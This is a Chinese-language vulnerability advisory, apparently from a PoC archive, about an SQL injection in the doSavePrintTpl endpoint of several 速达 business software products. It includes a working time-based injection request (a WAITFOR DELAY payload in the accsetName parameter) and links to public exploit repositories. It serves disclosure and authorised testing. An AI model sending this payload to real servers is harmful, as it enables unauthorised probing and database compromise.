---
title: 速达软件技术（广州）有限公司多款产品doSavePrintTpl存在SQL注入漏洞
cve: ''
severity: 中危
type: SQL注入
vendor: ''
product: doSavePrintTpl
published: '2025-02-14'
poc: Public
language: http
source: https://www.ddpoc.com/DVB-2025-8771.html
biupoc_url: https://poc.biu.life/ti/9jMr1V4QIrTVOW6Oqp4UC6yVMGPk1K3Z0t6emNK9tLbDLlP89O1bP2p7DrdNSy6CDTRBxniZrFHKvR-f7P5oBDBgcIV0DIezsxP1xCA0xOASB61rfvfU-zlePq6OqtJgyIGEds8U6ht4DplvZkH6icdHvsM
references:
- https://www.ddpoc.com/DVB-2025-8771.html
- https://cn-sec.com/archives/3970438.html
- https://cn-sec.com/archives/3872841.html
- https://github.com/Ice-001/POC-eeeeeeeeee-code
- https://www.tutusec.com/1470.html
---

# 速达软件技术（广州）有限公司多款产品doSavePrintTpl存在SQL注入漏洞

> 数据来源：[BiuPoC](https://poc.biu.life/ti/9jMr1V4QIrTVOW6Oqp4UC6yVMGPk1K3Z0t6emNK9tLbDLlP89O1bP2p7DrdNSy6CDTRBxniZrFHKvR-f7P5oBDBgcIV0DIezsxP1xCA0xOASB61rfvfU-zlePq6OqtJgyIGEds8U6ht4DplvZkH6icdHvsM) ｜ 归档时间：2026-12-09
> 仅用于安全研究与授权测试，请勿用于未授权访问。

## 概要

- **危害等级**：中危
- **漏洞类型**：SQL注入
- **影响产品**：doSavePrintTpl
- **收录日期**：2025-02-14
- **PoC 状态**：Public

## 描述

速达软件技术（广州）有限公司提供优秀的企业管理软件和卓越的技术解决方案，旗下多款产品doSavePrintTpl存在SQL注入漏洞，攻击者可利用此漏洞获取数据库敏感信息。

## PoC

```http
GET /common/print/print!doSavePrintTpl.action?report=1&rptid=1&employId=1&accsetName=1%27%3BWAITFOR+DELAY+%270%3A0%3A5%27--&modId=1 HTTP/1.1
```

独立文件：[`pocs/2025/2025_速达软件技术-广州-有限公司多款产品dosaveprinttpl存在sql注入漏洞.http`](../../pocs/2025/2025_速达软件技术-广州-有限公司多款产品dosaveprinttpl存在sql注入漏洞.http)


## 参考链接

- https://www.ddpoc.com/DVB-2025-8771.html
- https://cn-sec.com/archives/3970438.html
- https://cn-sec.com/archives/3872841.html
- https://github.com/Ice-001/POC-eeeeeeeeee-code
- https://www.tutusec.com/1470.html
